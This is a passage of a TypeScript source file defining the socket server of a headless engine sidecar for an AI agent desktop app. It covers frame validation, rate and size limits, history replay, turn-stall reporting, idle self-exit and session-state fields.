import { readWorkspaceJump, workspaceJumpAllowsQueuedInput, upgradeWorkspaceJumpState, workspaceJumpOperationSha256 } from '../../src/utils/workspaceJumpState.js'
import { canPersistHandoffTranscript, getTranscriptPath, recordQueueOperation, verifyActiveTranscriptTipDurably } from '../../src/utils/sessionStorage.js'
import { readAutoModeReviews } from '../../src/app-runtime/autoModeReviewPersistence.js'
import { reconstructQuestionSelection, recordQuestionSelections, type QuestionSelection } from '../../src/utils/questionSelections.js'
import type { UndeliveredPrompt } from './sessionResume.js'
import { getCwd } from '../../src/utils/cwd.js'
import { queryTimingBoundary } from '../../src/utils/queryProfiler.js'
import { isSessionPersistenceDisabled } from '../../src/bootstrap/state.js'
import type { WorkspaceObserver } from './workspaceObservation.js'
import { isLidWorkControl } from '../shared/lidClosed.js'
import { PLAN_APPROVE_OPTIONS } from '../shared/planApproval.js'
import {
  isWorkStatusRequest,
  WORK_STATUS_COUNT_LIMIT,
  WORK_STATUS_MAX_BYTES,
  type WorkStatusSummary,
} from '../shared/workStatus.js'
import type { LidWorkRuntime } from '../../src/services/lidClosedWork.js'
import { isPathTrusted } from '../../src/utils/config.js'
import { isCurrentBypassPolicyDisabled } from './permissionDomain.js'
import { InlineCommandRequests, inlineCommandMessageSchema } from './inlineCommandRequests.js'
/**
 * The headless Bun engine sidecar's socket server.
 *
 * Responsibilities (TRANSPORT-DECISION.md §4, SECURITY-MINIMUM §2):
 *
 *  1. Accept a real `AppSessionController` (normal startup builds it through
 *     `createRuntimeBackedAppSession`; explicit P1-0 probes use the fixture
 *     adapter over the same controller seam).
 *  2. Listen on a Unix-domain socket (D6 pin 1 — a socket file, NOT stdio and
 *     NOT a child-IPC pipe, so the engine can outlive its control surface).
 *  3. Raw-forward every controller event to the client: ship the whole
 *     `AppSessionEvent` (incl. `event.message: SDKMessage`) without a lossy
 *     mapper. Clone-on-serialize (Landmine 2) + JSON-safe
 *     assert (Landmine 1) at the boundary.
 *  4. Validate every inbound frame with `appClientMessageSchema` and apply the
 *     T4/T6/T6b/T7 hardening before any effect.
 *
 * This module has ZERO `electron` imports — it runs under bare Bun. The
 * supervisor (also Electron-free) spawns it; Electron main is merely a client of
 * the supervisor.
 */

import { randomUUID } from 'crypto'
import type { WorkspaceHandoffDisposition, WorkspaceHandoffReason, WorkspaceHandoffSnapshot } from '../shared/workspaceHandoff.js'
import { isWorkspaceHandoffSnapshot, isSettledWorkspaceRecoveryCandidate } from '../shared/workspaceHandoff.js'
import { open } from 'node:fs/promises'
import z from 'zod/v4'
import { lazySchema } from '../../src/utils/lazySchema.js'
import type {
  AppSessionController,
  AppSessionPrompt,
  AppQueuedTurnInput,
} from '../../src/app-runtime/AppSessionController.js'
import { createMessageEvent } from '../../src/app-runtime/sessionEvents.js'
import { createTurnFrameOwnership } from '../../src/app-runtime/turnFrameOwnership.js'
import type {
  AppPermissionRequest,
  AppPermissionResponse,
  AppSessionEvent,
} from '../../src/app-runtime/sessionEvents.js'
import type {
  SDKMessage,
  SDKUserMessage,
  SDKResultHandoff,
} from '../../src/entrypoints/agentSdkTypes.js'
import type { ToolPermissionContext, ToolPermissionRulesBySource } from '../../src/Tool.js'
import type { Message, MessageOrigin } from '../../src/types/message.js'
import type { QueuedCommand } from '../../src/types/textInputTypes.js'
import type { PermissionUpdate } from '../../src/types/permissions.js'
import {
  dequeue,
  dequeueAllMatching,
  enqueue,
  enqueuePendingNotification,
  flushQueueOperationsDurably,
  getCommandQueueSnapshot,
  removeByFilter,
  releaseTaskNotificationReservation,
  reserveCommandBatch,
  reserveTaskNotification,
  subscribeToCommandQueue,
} from '../../src/utils/messageQueueManager.js'
import { CROSS_SESSION_MESSAGE_TAG } from '../../src/constants/xml.js'
import { setCommandLifecycleListener } from '../../src/utils/commandLifecycle.js'
import { isAgentOutcomeOrigin, isCodeModeTaskWake, queuedCommandOrigin } from '../../src/utils/taskNotification.js'
import { toSDKMessageOriginProp } from '../../src/utils/messages/mappers.js'
import { permissionRuleValueFromString } from '../../src/utils/permissions/permissionRuleParser.js'
import { appClientMessageSchema } from '../../src/app-runtime/appSessionProtocol.js'
// C5 (P4-20) — the wire tool-name literal, imported from the ENGINE source the
// runtime mints permission requests with (appRuntimeCanUseTool.ts sets
// `tool_name: tool.name`), so the sidecar's tool gate can never drift from the
// real name. `prompt.js` is a constants-only module (no React graph).
import { ASK_USER_QUESTION_TOOL_NAME } from '../../src/tools/AskUserQuestionTool/prompt.js'
import { acceptQuestionVerb, questionVerbSchema } from './nonblockingQuestionMessages.js'
import type {
  AppClientMessage,
  AppSubmitMessage,
  AppSubmitPrompt,
  PermissionResponseMessage,
} from '../../src/app-runtime/appSessionProtocol.js'
import { parseThreadGoal } from '../../src/utils/threadGoal.js'
import { encodeFrame, FrameDecoder } from '../shared/framing.js'
import { mintDeliveryTrace, type DeliveryStage, type DeliveryTrace } from '../shared/deliveryTrace.js'
import {
  checkJsonSafe,
  omitUndefinedObjectProperties,
} from '../shared/jsonSafe.js'
import { scanForSecrets } from '../shared/secretGuard.js'
import { parsePeerNotice } from '../shared/peerNotice.js'
import { BROWSER_NAVIGATION_TOKEN, BROWSER_PANE_AT_CHECK, isBrowserVerb } from '../shared/browserPane.js'
import {
  HOST_REQUEST_TIMEOUT_MS,
  MAX_BROWSER_RESULT_BYTES,
  MAX_BROWSER_RESULT_BYTES_PER_WINDOW,
  MAX_HOST_REQUEST_ARG_CHARS,
  HANDOFF_STATE_WINDOW_MS,
  MAX_ANSWER_QUESTIONS,
  MAX_FRAME_BYTES,
  MAX_QUESTION_REPLY_FRAME_BYTES,
  MAX_QUESTION_REPLY_BYTES_PER_WINDOW,
  MAX_LARGE_SUBMIT_BYTES_PER_WINDOW,
  MAX_HANDOFF_STATE_BYTES,
  MAX_HANDOFF_STATES_PER_WINDOW,
  MAX_FRAMES_PER_WINDOW,
  MAX_GENERATED_IMAGE_PREVIEW_BYTES,
  MAX_HISTORY_LOAD_EARLIER_BYTES,
  MAX_HISTORY_LOAD_EARLIER_EXPANDED_BYTES,
  MAX_HISTORY_REPLAY_BYTES,
  MAX_HISTORY_REPLAY_FRAMES,
  MAX_OUTBOUND_FRAME_BYTES,
  MAX_PEER_TEXT_BYTES,
  MAX_PROMPT_BYTES,
  MAX_QUEUED_PROMPT_PREVIEW_CHARS,
  MAX_QUEUED_PROMPTS,
  MAX_QUEUED_PROMPT_BYTES,
  MAX_SUBMIT_FRAME_BYTES,
  MAX_QUESTION_ANSWER_CHARS,
  MAX_SUGGESTION_SELECTIONS,
  MAX_TEXT_FIELD_CHARS,
  RATE_WINDOW_MS,
} from '../shared/limits.js'
import {
  isImageSubmitPrompt,
  submitPromptSerializedBytes,
  validateSubmitPromptBudget,
} from '../shared/submitBudget.js'
import {
  SESSION_ACCOUNT_VERB_TYPES,
  HISTORY_REPLAY_TRUNCATION_REQUEST_ID,
  PERMISSION_SET_MODE_MODES,
  PROMPT_FORCE_VERB_TYPES,
  PROMPT_RECALL_VERB_TYPES,
  PROTOCOL_VERSION,
  REMOTE_VERB_TYPES,
  RUN_CONTROL_VERB_TYPES,
  SESSION_ACTION_VERB_TYPES,
  SETTINGS_VERB_TYPES,
  WORKSPACE_TRUST_VERB_TYPES,
  CONTEXT_BREAKDOWN_VERB_TYPES,
  HISTORY_LOAD_EARLIER_VERB_TYPES,
  TASK_CONTROL_VERB_TYPES,
  ACTIVITY_PRESENCES,
  HOST_REQUEST_ERROR_CODES,
  PEER_DELIVER_REFUSAL_REASONS,
  type AccountSwitchMessage,
  type ActivityPresence,
  type AskUserQuestionAnswerMessage,
  type ClientFrame,
  type ErrorFrame,
  type HostRequestArgs,
  type HostRequestError,
  type HostRequestErrorCode,
  type HostRequestValues,
  type HostRequestVerb,
  type WorkspaceHandoffMessage,
  type PermissionContextSnapshot,
  type QueuedPromptItem,
  type RecalledPrompt,
  type RemoteVerbMessage,
  type RunControlVerbMessage,
  type ServerFrame,
  type SessionActionResultFrame,
  type SessionActionVerbMessage,
  type SessionId,
  type SettingsVerbMessage,
  type SlashCatalogEntry,
  type TaskControlVerbMessage,
} from '../shared/protocol.js'
import {
  EDITABLE_SETTING_SOURCES,
  validateEditableSettingWrite,
} from '../shared/settingsEditable.js'
import {
  readEarlierDisplayHistory,
  type HistoryLoadEarlierReader,
} from './historyLoadEarlier.js'
import type { SidecarPermissionDomain } from './permissionDomain.js'
import type { SidecarSettingsDomain } from './settingsDomain.js'
import type { SidecarAgentConfigDomain } from './agentConfigDomain.js'
import type { SidecarGoalDomain } from './goalDomain.js'
import type { SidecarTasksDomain } from './tasksDomain.js'
import type { SidecarWorkersDomain } from './workersDomain.js'
import type { SidecarLeaseDomain } from './leaseDomain.js'
import type { SidecarPanelTaskReaper } from './panelTaskReaper.js'
import type {
  SidecarTaskControlDomain,
} from './taskControlDomain.js'
import type { SidecarRunControlsDomain } from './runControlsDomain.js'
import type { SidecarSessionActionsDomain } from './sessionActionsDomain.js'
import type { SidecarContextBreakdownDomain } from './contextBreakdownDomain.js'
import type { ContextBreakdownSnapshot } from '../shared/protocol.js'
import {
  createSessionTitleGenerator,
  type SessionTitleDeps,
  type SessionTitleGenerator,
} from './sessionTitleGen.js'
import type { SidecarAccountsDomain } from './accountsDomain.js'
import type { SidecarWorkspaceTrustDomain } from './workspaceTrustDomain.js'
import type { SidecarDiagnosticsDomain } from './diagnosticsDomain.js'
import type { SidecarRemoteSettingsDomain } from './remoteSettingsDomain.js'
import type { PermissionDisplayFacts } from './permissionDomain.js'

/**
 * Why an outbound frame was refused, one value per refusing site. Closed and
 * named for the mechanism so a drop record stays a metadata record: the frame's
 * own content is the thing that must not reach the diagnostics descriptor.
 */
export type OutboundDropReason =
  | 'clone_failed'
  | 'not_json_safe'
  | 'secret_key'
  | 'encode_failed'
  | 'oversize'

export type SidecarSocketLike = {
  write(data: Uint8Array, onFlushed?: () => void): void
  end(): void
}

/** A live client connection on the sidecar socket. */
type Connection = {
  socket: SidecarSocketLike
  decoder: FrameDecoder
  rateWindowStart: number
  rateCount: number
  /** Removed connections must not route late transport chunks into the engine. */
  closed: boolean
  deliveryConnectionEpoch: number
  /**
   * The oldest message THIS reader has already been sent as restored history,
   * and therefore the point its deeper read has to reach back from. Set from
   * the tail `sendHistoryReplay` actually put on this socket (which is what the
   * caps kept, not what was loaded), and moved further back by each successful
   * `history.loadEarlier` on this connection.
   *
   * Per CONNECTION, not per session: every attaching reader is replayed the
   * same original tail, so a session-wide anchor advanced by one reader would
   * leave the next one asking for a prefix it was never sent, and recovering
   * nothing. Null means this reader was sent no identifiable restored history,
   * so there is no anchor to diff a deeper read against.
   *
   * SUPERSEDED, when present, by the main-authored `viewAnchorUuid` on the
   * request frame: this field is what the socket SENT, which stops being what
   * the pane HOLDS once main's replay ring evicts or a renderer reload rebuilds
   * from it (HISTORY-LOAD-EARLIER.md §The view anchor).
   */
  loadEarlierAnchorUuid: string | null
  /** True when replay included a top-level display message, even one without a UUID. */
  loadEarlierReplayed: boolean
  /**
   * Latched when a deeper read reaches this reader's head. Later requests are
   * answered from the flag, so an already-whole transcript never pays another
   * 16 MiB read plus its subagent files. Per connection for the same reason the
   * anchor is: a reader that never recovered anything is not complete because
   * another one is.
   */
  loadEarlierComplete: boolean
  loadEarlierReadBytes: number
  loadEarlierTerminalMessage: string | null
  loadEarlierViewId: string | null
  loadEarlierUnavailableParentToolUseIds: Set<string>
  /** Independent of document identity: a reset and same-document retry is still a new generation. */
  loadEarlierGeneration: number
  /** Rejected frames inside the recovered range cannot be restored by advancing its head. */
  loadEarlierOmitted: boolean
  /** Initial replay may already contain a hole inside its tail, below every recovery anchor. */
  loadEarlierReplayOmitted: boolean
}

/**
 * Quiet time inside a running turn before it is reported stalled. Long enough
 * that a slow tool or a long model response is not mistaken for a hang; the
 * 2026-08-10 turn was quiet for hours.
 */
export const DEFAULT_TURN_STALL_MS = 10 * 60 * 1000

/**
 * What this server can say about a turn without inferring anything: it holds
 * the active-turn flag, the clock, and whether the turn's `result` message has
 * come out of the engine yet. `phase` is populated from those and nothing else.
 */
export type SidecarTurnLifecycleEvent =
  | { kind: 'started' }
  | { kind: 'completed'; durationMs: number; outcome: 'ok' | 'failed' }
  | {
      kind: 'stalled'
      elapsedMs: number
      /**
       * `post_result` is the 2026-08-10 shape: the engine emitted its result and
       * the submit promise never settled, so the stall is on the post-turn path.
       * `awaiting_result` means the turn itself went quiet. `unknown` means no
       * engine event has been seen at all since the turn started, which is the
       * honest answer rather than a guess at which side is hung.
       */
      phase: 'awaiting_result' | 'post_result' | 'unknown'
    }

export type SidecarServerOptions = {
  sessionId: SessionId
  engineSessionId: string
  /** Trusted process identity minted by the supervisor before spawn. */
  generation?: string
  controller: AppSessionController
  /** Saved input for review, never command-queue or model admission. */
  recoveredPrompts?: readonly UndeliveredPrompt[]
  loadRecoveredPrompts?: () => Promise<readonly UndeliveredPrompt[]>
  recoveredUnavailableCount?: number
  /**
   * Optional socket-only wrapper. Production uses this to carry metadata-only
   * delivery identity without changing the raw `ServerFrame` schema observed by
   * server tests and other in-process consumers.
   */
  wrapOutboundFrame?: (frame: ServerFrame, trace: DeliveryTrace) => unknown
  /** Causal descriptor emitted at the actual sidecar boundary, never frame data. */
  onDeliveryStage?: (trace: DeliveryTrace, stage: Extract<DeliveryStage, 'engine.produced' | 'sidecar.received' | 'sidecar.socket.queued' | 'sidecar.socket.sent'>, frameKind: string) => void
  /**
   * A frame this server refuses to ship. The `log` lines below stay the live
   * debugging copy; this is the durable one, because stderr is inherited and
   * unpersisted (`app/supervisor/supervisor.ts`). Metadata only, per
   * decisions/OBSERVABILITY-MINIMUM.md §5.
   */
  onFrameDropped?: (reason: OutboundDropReason, frameKind: ServerFrame['kind']) => void
  /**
   * Turn lifecycle, the highest-value record the 2026-08-10 hang investigation
   * asked for (item A1). `started`/`completed` pair on every route; `stalled`
   * fires at most once per turn, after `turnStallMs` with no engine event, and
   * deliberately leaves the turn hung — killing it would destroy the state that
   * explains it (OBSERVABILITY-MINIMUM.md §3).
   */
  onTurnLifecycle?: (event: SidecarTurnLifecycleEvent) => void
  onConnectionReady?: () => void
  /** Quiet interval before a running turn is reported stalled. */
  turnStallMs?: number
  /**
   * Permissions domain capability (P2-4). Optional because the P1-0 probe
   * fixture has no engine app-state store; when absent, `permission.setMode`
   * fails closed and no `permission.context` snapshots are emitted.
   */
  permissions?: SidecarPermissionDomain
  /**
   * Settings read-seam (P4-3). Optional because the P1-0 probe fixture has no
   * cwd-configured engine; when absent, no `settings.snapshot` frame is emitted.
   */
  settings?: SidecarSettingsDomain
  /**
   * Agent config read-seam (P4-7). Optional because the P1-0 probe fixture has no
   * cwd-configured engine; when absent, no `agent-config.snapshot` frame is emitted.
   */
  agentConfig?: SidecarAgentConfigDomain
  /**
   * Goals read-seam (P4-10). Optional because the P1-0 probe fixture has no engine
   * app-state store; when absent, no `thread-goal.snapshot` frame is emitted.
   */
  goals?: SidecarGoalDomain
  /**
   * Tasks read-seam (P4-9). Optional because the P1-0 probe fixture has no engine
   * app-state store; when absent, no `tasks.snapshot` frame is emitted.
   */
  tasks?: SidecarTasksDomain
  /**
   * Live worker read-seam. When present, a `workers.snapshot` frame is emitted
   * on attach and re-broadcast on task changes.
   */
  workers?: SidecarWorkersDomain
  /**
   * Codex lease read-seam (P4-32b, L1). When present, a `lease.snapshot` frame is
   * emitted on attach and re-broadcast on the same store change as workers;
   * when absent, no lease frame is emitted. Outbound only, no lease verb.
   */
  leases?: SidecarLeaseDomain
  /**
   * Task-control write-seam (P4-8b) — the deferred worker Stop/kill verb. When
   * present, a `task.stop` verb dispatches the engine's own `stopTask`; when
   * absent, the verb fails closed (`internal_error`). Read-only, no snapshot of its
   * own — the kill's store mutation drives the `tasks`/`workers` re-broadcasts.
   */
  taskControl?: SidecarTaskControlDomain
  lidWork?: LidWorkRuntime
  /**
   * Terminal-worker eviction deadline owner. When present, it is started with the
   * server and stopped on `close()`, so a finished worker leaves `AppState.tasks`
   * at its `evictAfter` stamp instead of lingering on the docked roster; when
   * absent, terminal workers are only evicted on the next turn boundary.
   */
  panelTaskReaper?: SidecarPanelTaskReaper
  /**
   * Composer run-controls read-seam + write verbs (P4-24c). When present, a
   * `run-controls.snapshot` frame is emitted on attach and re-broadcast on the
   * store change a `model.set`/`effort.set`/`fast.set` verb causes; when absent,
   * no run-controls frame is emitted and the verbs fail closed.
   */
  runControls?: SidecarRunControlsDomain
  /**
   * Session-action write verbs over the engine's own persistence and live
   * conversation controller. Optional because the P1-0 probe fixture has no
   * engine; when absent, the verbs fail closed with an internal_error.
   */
  sessionActions?: SidecarSessionActionsDomain
  /**
   * Context-breakdown read-seam — the per-category occupancy behind the composer
   * donut's popover. Optional because the P1-0 probe fixture has no engine; when
   * absent, no `context-breakdown.snapshot` frame is emitted and the popover
   * renders its aggregate row alone.
   */
  contextBreakdown?: SidecarContextBreakdownDomain
  /**
   * Accounts read-seam + lifecycle verbs (P4-5). Optional because the P1-0 probe
   * fixture has no engine; when absent, no `accounts.snapshot` frame is emitted
   * and account verbs fail closed.
   */
  accounts?: SidecarAccountsDomain
  /**
   * Workspace-trust read-seam (P4-14). Optional because the P1-0 probe fixture
   * has no cwd-configured engine; when absent, no `workspace-trust.snapshot`
   * frame is emitted.
   */
  workspaceTrust?: SidecarWorkspaceTrustDomain
  /**
   * Sidecar-local continuation after the workspace-trust domain persisted and
   * re-read a trusted state. It carries no renderer-provided value.
   */
  onWorkspaceTrusted?: () => void
  /**
   * Diagnostics read-seam (P4-14). Optional because the P1-0 probe fixture has
   * no cwd-configured engine; when absent, no `diagnostics.snapshot` frame is
   * emitted.
   */
  diagnostics?: SidecarDiagnosticsDomain
  workspaceObserver?: WorkspaceObserver
  /**
   * RemoteSettings read-seam + verbs (P4-13, D3 cut scope). Optional because the
   * P1-0 probe fixture has no engine app-state store or cwd-configured command
   * catalog; when absent, no `remoteSettings.snapshot` frame is emitted and
   * RemoteSettings verbs fail closed.
   */
  remoteSettings?: SidecarRemoteSettingsDomain
  /**
   * The session's user-invocable slash commands WITH display metadata (name +
   * description + optional arg hint), built at spawn from the sidecar's
   * `getCommands` catalog (`sessionController.ts`). Sent to each attaching
   * connection on connect as a read-only `slash-catalog.snapshot`, so the composer
   * picker renders rich rows (prototype parity) before the first turn — the engine
   * otherwise ships names-only on the per-turn `system/init.slash_commands`
   * (`QueryEngine.ts:598`). Spawn-frozen, so never re-broadcast. Absent in probe
   * mode / when the catalog load degraded to empty.
   */
  slashCatalog?: readonly SlashCatalogEntry[]
  /**
   * Restored-session display history (F2 — decisions/RESTORE-HISTORY.md): an
   * archival prefix followed by the exact visible projection of the engine's
   * compacted seed. Replayed to each attaching connection as `replay: true`
   * event frames after `ready`, capped + truncation-signalled. Absent for fresh
   * sessions.
   */
  history?: readonly SDKMessage[]
  /** Display loader omitted an older archival prefix before wire capping. */
  historySourceTruncated?: boolean
  unavailableParentToolUseIds?: readonly string[]
  /**
   * Rebuild the marker-aware display transcript from a retained engine seed.
   * Production supplies the same projector used during initial resume.
   */
  projectHistory?: (
    retainedMessages: Message[],
  ) => Promise<{ history: SDKMessage[]; truncated: boolean; unavailableParentToolUseIds?: string[] }>
  /**
   * The deeper transcript read behind `history.loadEarlier`
   * (decisions/HISTORY-LOAD-EARLIER.md). Defaults to the REAL engine-backed
   * reader (`historyLoadEarlier.ts`), so production never has to remember to
   * wire it and a stubbed one is only ever a deliberate test choice. It takes no
   * arguments on purpose: the transcript is resolved from the engine's own live
   * session identity, never from frame content.
   */
  loadEarlierHistory?: HistoryLoadEarlierReader
  /** True when resume detected a turn that ended before an assistant response. */
  turnInterrupted?: boolean
  /**
   * Idle self-exit TTL in ms (CC-3, docs O1 / SESSION-LIFETIME §2). When no
   * supervisor connection has been active for this long, `onIdle` fires so the
   * process can self-terminate — bounding the lifetime of a host-crash orphan,
   * which otherwise has no reaper until the next app launch (and none at all if
   * its registry row is evicted first). This is an ADDITIVE time-based self-exit,
   * NOT parent-binding (SESSION-LIFETIME L2): the sidecar decides on elapsed idle,
   * never on a parent channel — die-with-window stays supervisor behavior. A live
   * connection cancels the timer; the first disconnect (or construction with zero
   * connections) starts it. `undefined`/`<= 0` disables the timer.
   */
  idleTtlMs?: number
  /**
   * Fires when `idleTtlMs` elapses with zero active connections. `index.ts`
   * passes cleanup()+`process.exit(0)`; tests pass a spy. Never called while a
   * connection is open (a live connection clears the timer). Absent ⇒ the timer
   * is never armed regardless of `idleTtlMs`.
   */
  onIdle?: () => void
  /**
   * IDLE-PARK (decisions/IDLE-PARK.md §2/§3) — fires when an `app.park` frame
   * passes the park gate (no active turn, no pending permission, no running/
   * pending task) and the parking latch is set. `index.ts` passes
   * cleanup()+`process.exit(PARKED_EXIT_CODE)`; tests pass a spy. Absent ⇒ park
   * is not wired (e.g. the probe fixture) and every `app.park` is declined —
   * there is nothing to exit, so latching would only wedge the session.
   */
  onPark?: () => void
  /**
   * P4-6 title-rider: true when this session was resumed (has restored history).
   * A resumed session already carries its title and history, so its first turn
   * this run is a continuation — retitling it from that prompt would mislabel it.
   * The title generator skips generation entirely when set. Defaults to false.
   */
  resumed?: boolean
  /**
   * P4-6 title-rider: override the engine title deps in tests (generate / existing-
   * title check / persist). Absent ⇒ `realSessionTitleDeps` (the TUI machinery),
   * so production never injects and a test never needs the Haiku round-trip.
   */
  titleDeps?: SessionTitleDeps
  /** Test seam for the live generated-image preview read. */
  readGeneratedImage?: (filePath: string) => Promise<Uint8Array | null>
  /** Test seam for targeted session-action result sizing. */
  sessionActionResultMaxBytes?: number
  /** Structured logger; defaults to stderr. Never logs secrets. */
  log?: (line: string) => void
}

/**
 * Which server currently holds the engine's single-slot command-lifecycle
 * listener (D1a). Module-scoped because the slot itself is module-scoped in the
 * engine: without this, a second server's `close()` would silently disarm a
 * live one.
 */
let commandLifecycleOwner: SidecarServer | null = null

/**
 * The published-key value for "nothing is waiting" (D1a). A session starts here
 * rather than at `null`, because `null` is a state no snapshot can ever equal:
 * the first unrelated queue event of the session would read as a change and
 * publish an empty list, which is precisely the frame the attach path suppresses
 * as noise.
 */
const EMPTY_QUEUED_PROMPTS_KEY = JSON.stringify([])

/**
 * What `crypto.randomUUID` produces, and therefore what the engine's queue uuid
 * type admits. Used only to decide whether main's peer message id can BE the
 * queue uuid (`peerQueueUuid`); nothing is refused on it.
 */
const UUID_SHAPE =
  /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i

/**
 * Wires a controller to a connection-handling façade. The transport (Bun's
 * `Bun.listen({ unix })`) is created by the caller and delivers raw byte chunks
 * to `handleData`; this class owns framing, validation, and forwarding. Keeping
 * the transport injectable makes the security logic unit-testable without a real
 * socket.
 */
export class SidecarServer {
  private readonly sessionId: SessionId
  private readonly engineSessionId: string
  private readonly generation: string
  private readonly controller: AppSessionController
  private readonly inlineCommands = new InlineCommandRequests()
  private inlineCommandPending = 0
  private inlineCommandRunningRequest: string | null = null
  private get inlineCommandActive(): boolean { return this.inlineCommandPending > 0 }
  private readonly permissions: SidecarPermissionDomain | null
  private readonly settings: SidecarSettingsDomain | null
  private readonly agentConfig: SidecarAgentConfigDomain | null
  private readonly goals: SidecarGoalDomain | null
  private readonly tasks: SidecarTasksDomain | null
  private readonly lidWork: LidWorkRuntime | null
  private lidWorkSequence = 0
  private workStatusSequence = 0
  private lidWorkRate = { at: 0, count: 0 }
  private readonly workers: SidecarWorkersDomain | null
  private readonly leases: SidecarLeaseDomain | null
  private readonly taskControl: SidecarTaskControlDomain | null
  private readonly panelTaskReaper: SidecarPanelTaskReaper | null
  private readonly runControls: SidecarRunControlsDomain | null
  private readonly sessionActions: SidecarSessionActionsDomain | null
  private readonly contextBreakdown: SidecarContextBreakdownDomain | null
  /** Serialises the (transcript-reading, tokenizing) breakdown analysis. */
  private contextBreakdownInFlight = false
  /** A trigger that arrived mid-analysis, re-run once the current one settles. */
  private contextBreakdownPending = false
  /** When the last analysis completed, for the freshness floor below. */
  private contextBreakdownComputedAt = 0
  /** The last snapshot, re-broadcast instead of recomputing inside the floor. */
  private contextBreakdownLast: ContextBreakdownSnapshot | null = null
  /** Local generation counter to guard against analysis races with invalidations. */
  private contextBreakdownGeneration = 0

  private invalidateContextBreakdown(): void {
    this.contextBreakdownLast = null
    this.contextBreakdownComputedAt = 0
    this.contextBreakdownGeneration += 1
  }
  private readonly accounts: SidecarAccountsDomain | null
  private readonly workspaceTrust: SidecarWorkspaceTrustDomain | null
  private readonly onWorkspaceTrusted: (() => void) | null
  private readonly diagnostics: SidecarDiagnosticsDomain | null
  private unsubscribeDiagnostics: (() => void) | null = null
  private diagnosticsStartTimer: ReturnType<typeof setTimeout> | null = null
  private diagnosticsRequested = false
  private diagnosticsStarted = false
  private readonly workspaceObserver: WorkspaceObserver | undefined
  private readonly remoteSettings: SidecarRemoteSettingsDomain | null
  private readonly slashCatalog: readonly SlashCatalogEntry[]
  private history: readonly SDKMessage[]
  private historySourceTruncated: boolean
  private unavailableParentToolUseIds: readonly string[]
  private readonly projectHistory: ((
    retainedMessages: Message[],
  ) => Promise<{ history: SDKMessage[]; truncated: boolean; unavailableParentToolUseIds?: string[] }>) | null
  private readonly loadEarlierHistory: HistoryLoadEarlierReader
  /**
   * One deeper read per session at a time (decisions/HISTORY-LOAD-EARLIER.md
   * §Bounds). Enforced HERE and not in the renderer's disabled control, per
   * SECURITY-MINIMUM R2: renderer-side checks are UX, never the boundary.
   */
  private loadEarlierInFlight = false
  private readonly turnInterrupted: boolean
  private readonly idleTtlMs: number
  private readonly onIdle: (() => void) | null
  /** IDLE-PARK — the gated self-exit closure (null ⇒ park unwired, see options). */
  private readonly onPark: (() => void) | null
  /** P4-6 title-rider — the one-shot AI-title generator for this session. */
  private readonly titleGenerator: SessionTitleGenerator
  private readonly readGeneratedImage: (
    filePath: string,
  ) => Promise<Uint8Array | null>
  private readonly sessionActionResultMaxBytes: number
  private readonly generatedImageToolUseIds = new Set<string>()
  private readonly log: (line: string) => void
  private readonly wrapOutboundFrame: ((frame: ServerFrame, trace: DeliveryTrace) => unknown) | null
  private readonly onDeliveryStage: ((trace: DeliveryTrace, stage: Extract<DeliveryStage, 'engine.produced' | 'sidecar.received' | 'sidecar.socket.queued' | 'sidecar.socket.sent'>, frameKind: string) => void) | null
  private readonly onFrameDropped: ((reason: OutboundDropReason, frameKind: ServerFrame['kind']) => void) | null
  private readonly onTurnLifecycle: ((event: SidecarTurnLifecycleEvent) => void) | null
  private readonly onConnectionReady: (() => void) | undefined
  private readonly turnStallMs: number
  /** Turn-scoped stall state; all of it is reset by the next `startTurn`. */
  private turnStartedAtMs = 0
  private readonly turnFrames = createTurnFrameOwnership()
  private turnLastEventAtMs = 0
  private turnEventCount = 0
  private turnResultSeen = false
  private turnResultSucceeded = false
  private turnResultFailed = false
  private turnStallReported = false
  private turnStallTimer: ReturnType<typeof setTimeout> | null = null
  private readonly deliveryStreamEpoch = randomUUID()
  private readonly deliveryProcessInstanceId = randomUUID()
  private deliverySequence = 0
  private deliveryConnectionEpoch = 0
  private readonly connections = new Set<Connection>()
  private unsubscribe: (() => void) | null = null
  private unsubscribeHandoffStatus: (() => void) | null = null
  private recoveryPreparation: { operationId: string; recoveryId: string; connection: Connection } | null = null
  private handoffExecutionTask: Promise<void> | null = null
  private handoffStateWindow = 0
  private handoffStateCount = 0
  private handoffStateTimer: ReturnType<typeof setTimeout> | null = null
  private unsubscribePermissionContext: (() => void) | null = null
  private unsubscribeAgentConfigSnapshot: (() => void) | null = null
  private unsubscribeGoalSnapshot: (() => void) | null = null
  private unsubscribeTasksSnapshot: (() => void) | null = null
  private unsubscribeWorkersSnapshot: (() => void) | null = null
  private unsubscribeLeaseSnapshot: (() => void) | null = null
  private unsubscribeRunControlsSnapshot: (() => void) | null = null
  private unsubscribeTaskNotificationQueue: (() => void) | null = null
  private stopPanelTaskReaper: (() => void) | null = null
  private activeTurn = false
  private manualCloseRequested = false
  private readonly closeCancelledManualCommands = new Map<string, QueuedCommand>()
  private readonly recoveredPrompts = new Map<string, { prompt: AppSubmitPrompt; source: UndeliveredPrompt }>()
  private recoveredPromptCount = 0
  private recoveredPromptBytes = 0
  private readonly recoveredUnavailableCount: number
  private readonly loadRecoveredPrompts: SidecarServerOptions['loadRecoveredPrompts']
  private recoveredRecallInFlight = false
  private closeCancellationWrites: Promise<void> | null = null
  private destinationHandoffOperation: string | null = null
  private destinationHandoffProviderInterruptible = false
  private sourceHandoffOperation: string | null = null
  private handoffResult: { operationId: string; tipUuid: string; toolUseId: string } | null = null
  private handoffReadySent = false
  private handoffCancellationSent = false
  private unacceptedHandoffOperation: string | null = null
  private unacceptedHandoffSettlement = false

  /** Queue listeners are synchronous; drain only from a later microtask. */
  private taskNotificationDrainScheduled = false
  /** Set before unsubscription so an already-scheduled queue microtask is inert. */
  private closed = false
  /** A non-QueryEngine adapter completed without durable-input acknowledgement. */
  private taskNotificationAwaitingDurableAcceptance = false
  /**
   * HOST-REQUEST-PLANE §5 — the request client's in-flight table. One entry per
   * `host.request` this sidecar has sent and not yet had answered, keyed by the
   * `requestId` IT minted. A `host.result` whose id matches nothing here is
   * dropped and logged (§2); a request that times out is settled with a typed
   * failure and its entry removed, so nothing here can grow without bound and no
   * caller can hang.
   */
  private readonly pendingHostRequests = new Map<
    string,
    {
      verb: HostRequestVerb
      settle: (result: HostRequestOutcome<HostRequestVerb>) => void
      timer: ReturnType<typeof setTimeout>
      /** The verb's own value schema, so the result is validated per verb (HR5). */
      valueSchema: z.ZodType
    }
  >()
  /**
   * The last `activity` presence published, so a recomputation that lands on the
   * same answer costs no frame. `null` means nothing has been published yet,
